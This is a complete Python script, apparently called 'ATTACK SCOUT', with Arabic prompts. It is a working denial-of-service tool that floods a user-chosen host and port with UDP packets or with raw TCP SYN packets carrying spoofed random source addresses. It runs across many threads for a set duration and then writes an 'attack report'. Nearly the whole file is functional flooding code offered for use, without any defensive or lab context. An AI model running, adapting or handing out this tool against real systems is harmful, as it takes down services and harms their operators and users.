#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import time
import random
import threading
import socket
import struct
from datetime import datetime

# ===== إعدادات الألوان =====
RESET = "\033[0m"
RED = "\033[91m"
DIM = "\033[2m"
BOLD = "\033[1m"
GREY = "\033[90m"

BANNER = rf"""
{RED}{BOLD}
      ▄████  ████████ ████████  ██████   ██████   █████  ██   ██
     ██   ██    ██       ██    ██    ██ ██    ██ ██   ██ ██   ██
     ███████    ██       ██    ██    ██ ██    ██ ███████ ███████
     ██   ██    ██       ██    ██    ██ ██    ██ ██   ██ ██   ██
     ██   ██    ██       ██     ██████   ██████  ██   ██ ██   ██

                ATTACK SCOUT  —  (UDP & TCP SYN Flood)
{RESET}{DIM}         دمج مع دعم Threads | مطلوب صلاحيات ROOT للهجمات TCP SYN{RESET}
"""

BOX_TOP = f"{RED}┌" + "─" * 70 + f"┐{RESET}"
BOX_BOT = f"{RED}└" + "─" * 70 + f"┘{RESET}"

METHODS = ["udp-flood", "tcp-syn"]

def clear():
    os.system("cls" if os.name == "nt" else "clear")

def prompt_nonempty(label, default=None, validator=None):
    while True:
        val = input(f"{GREY}{label}{RESET} ").strip() or (default or "")
        if not val:
            print(f"{RED}⚠ أدخل قيمة صحيحة.{RESET}")
            continue
        if validator and not validator(val):
            print(f"{RED}⚠ قيمة غير صالحة.{RESET}")
            continue
        return val

def is_ip_or_host(s: str) -> bool:
    if len(s) < 3:
        return False
    allowed = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.-"
    return all(ch in allowed for ch in s)

def is_port(s: str) -> bool:
    if not s.isdigit():
        return False
    p = int(s)
    return 1 <= p <= 65535

def is_pos_int(s: str) -> bool:
    return s.isdigit() and int(s) > 0

def draw_header():
    print(BANNER)

def draw_form(target, tsec, port, method, threads_count, pps):
    print(BOX_TOP)
    print(f"{RED}│{RESET} TARGET  > {target}".ljust(71) + f"{RED}│{RESET}")
    print(f"{RED}│{RESET} TIME    > {tsec} seconds".ljust(71) + f"{RED}│{RESET}")
    print(f"{RED}│{RESET} PORT    > {port}".ljust(71) + f"{RED}│{RESET}")
    print(f"{RED}│{RESET} METHOD  > {method}".ljust(71) + f"{RED}│{RESET}")
    print(f"{RED}│{RESET} THREADS > {threads_count}".ljust(71) + f"{RED}│{RESET}")
    print(f"{RED}│{RESET} PPS     > {pps} packets/send".ljust(71) + f"{RED}│{RESET}")
    print(BOX_BOT)

def progress_bar(total_seconds):
    start = time.time()
    width = 40
    while True:
        elapsed = time.time() - start
        if elapsed > total_seconds:
            elapsed = total_seconds
        pct = elapsed / total_seconds if total_seconds else 1
        filled = int(pct * width)
        bar = "[" + "#" * filled + "-" * (width - filled) + "]"
        sys.stdout.write(
            f"\r{GREY}Running attack{RESET} {bar} {int(elapsed)}/{total_seconds}s "
        )
        sys.stdout.flush()
        if elapsed >= total_seconds:
            break
        time.sleep(0.1)
    print()

def save_report(target, tsec, port, method, threads_count, pps):
    os.makedirs("reports", exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    path = os.path.join("reports", f"attack_report_{stamp}.txt")
    with open(path, "w", encoding="utf-8") as f:
        f.write(f"""
=== ATTACK SCOUT Report ===
Timestamp: {datetime.now().isoformat()}
Target   : {target}
Time (s) : {tsec}
Port     : {port}
Method   : {method}
Threads  : {threads_count}
Packets/Send: {pps}
Result   : Attack finished
""")
    return path

# ====== Helpers for TCP SYN Flood ======
def checksum(msg):
    s = 0
    # Summing 16-bit words
    for i in range(0, len(msg), 2):
        w = (msg[i] << 8) + (msg[i+1] if i+1 < len(msg) else 0)
        s = s + w
    s = (s >> 16) + (s & 0xffff)
    s = s + (s >> 16)
    s = ~s & 0xffff
    return s

def create_ip_header(src_ip, dst_ip):
    ip_ihl = 5
    ip_ver = 4
    ip_tos = 0
    ip_tot_len = 20 + 20  # IP header + TCP header
    ip_id = random.randint(0, 65535)
    ip_frag_off = 0
    ip_ttl = 64
    ip_proto = socket.IPPROTO_TCP
    ip_check = 0
    ip_saddr = socket.inet_aton(src_ip)
    ip_daddr = socket.inet_aton(dst_ip)

    ip_ihl_ver = (ip_ver << 4) + ip_ihl

    ip_header = struct.pack('!BBHHHBBH4s4s', 
        ip_ihl_ver, ip_tos, ip_tot_len, ip_id, ip_frag_off, ip_ttl, ip_proto, ip_check, ip_saddr, ip_daddr)

    ip_check = checksum(ip_header)
    ip_header = struct.pack('!BBHHHBBH4s4s', 
        ip_ihl_ver, ip_tos, ip_tot_len, ip_id, ip_frag_off, ip_ttl, ip_proto, ip_check, ip_saddr, ip_daddr)

    return ip_header

def create_tcp_syn_header(src_ip, dst_ip, src_port, dst_port):
    tcp_seq = random.randint(0, 4294967295)
    tcp_ack_seq = 0
    tcp_doff = 5  # Data offset: 5 * 4 = 20 bytes
    tcp_flags = 0x02  # SYN flag
    tcp_window = socket.htons(5840)
    tcp_check = 0
    tcp_urg_ptr = 0

    tcp_offset_res = (tcp_doff << 4) + 0

    tcp_header = struct.pack('!HHLLBBHHH',
        src_port, dst_port, tcp_seq, tcp_ack_seq, tcp_offset_res, tcp_flags, tcp_window, tcp_check, tcp_urg_ptr)

    # Pseudo header for checksum calculation
    pseudo_source_ip = socket.inet_aton(src_ip)
    pseudo_dest_ip = socket.inet_aton(dst_ip)
    placeholder = 0
    protocol = socket.IPPROTO_TCP
    tcp_length = len(tcp_header)

    pseudo_header = struct.pack('!4s4sBBH',
        pseudo_source_ip, pseudo_dest_ip, placeholder, protocol, tcp_length)

    psh = pseudo_header + tcp_header

    tcp_check = checksum(psh)

    tcp_header = struct.pack('!HHLLBBHHH',
        src_port, dst_port, tcp_seq, tcp_ack_seq, tcp_offset_res, tcp_flags, tcp_window, tcp_check, tcp_urg_ptr)

    return tcp_header

def tcp_syn_flood(target, port, duration, pps):
    timeout = time.time() + duration

    # تحقق من صلاحيات root
    if os.geteuid() != 0:
        print(f"{RED}⚠ تحتاج صلاحيات root لتشغيل هجوم TCP SYN.{RESET}")
        return

    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    except Exception as e:
        print(f"{RED}⚠ خطأ في إنشاء raw socket: {e}{RESET}")
        return

    while time.time() < timeout:
        for _ in range(pps):
            try:
                src_ip = f"192.168.{random.randint(0,255)}.{random.randint(0,255)}"
                dst_ip = target
                src_port = random.randint(1024, 65535)
                ip_header = create_ip_header(src_ip, dst_ip)
                tcp_header = create_tcp_syn_header(src_ip, dst_ip, src_port, port)
                packet = ip_header + tcp_header
                sock.sendto(packet, (dst_ip, 0))
            except Exception:
                pass

def udp_flood(target, port, duration, pps):
    timeout = time.time() + duration
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = random._urandom(1024)
    while time.time() < timeout:
        for _ in range(pps):
            try:
                sock.sendto(data, (target, port))
            except Exception:
                pass

def main():
    clear()
    draw_header()

    target = prompt_nonempty("TARGET >", validator=is_ip_or_host)
    port = int(prompt_nonempty("PORT >", default="80", validator=is_port))
    tsec = int(prompt_nonempty("TIME (seconds) >", default="60", validator=is_pos_int))
    threads_count = int(prompt_nonempty("Threads >", default="10", validator=is_pos_int))
    pps = int(prompt_nonempty("Packets per send >", default="10", validator=is_pos_int))
    method_in = prompt_nonempty(f"METHOD ({'/'.join(METHODS)}) >", default=METHODS[0])
    method = method_in if method_in in METHODS else METHODS[0]

    clear()
    draw_header()
    draw_form(target, tsec, port, method, threads_count, pps)

    print(f"{RED}بدء الهجوم على {target}:{port} بالأسلوب {method} لمدة {tsec} ثانية و{threads_count} خيوط...{RESET}")

    threads = []
    attack_func = udp_flood if method == "udp-flood" else tcp_syn_flood

    for _ in range(threads_count):
        t = threading.Thread(target=attack_func, args=(target, port, tsec, pps))
        t.start()
        threads.append(t)

    progress_bar(tsec)

    for t in threads:
        t.join()

    print(f"{RED}انتهى الهجوم.{RESET}")

    report = save_report(target, tsec, port, method, threads_count, pps)
    print(f"{BOLD}{RED}✓ تم حفظ تقرير الهجوم في:{RESET} {report}\n")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{RED}تم الإيقاف بواسطة المستخدم.{RESET}")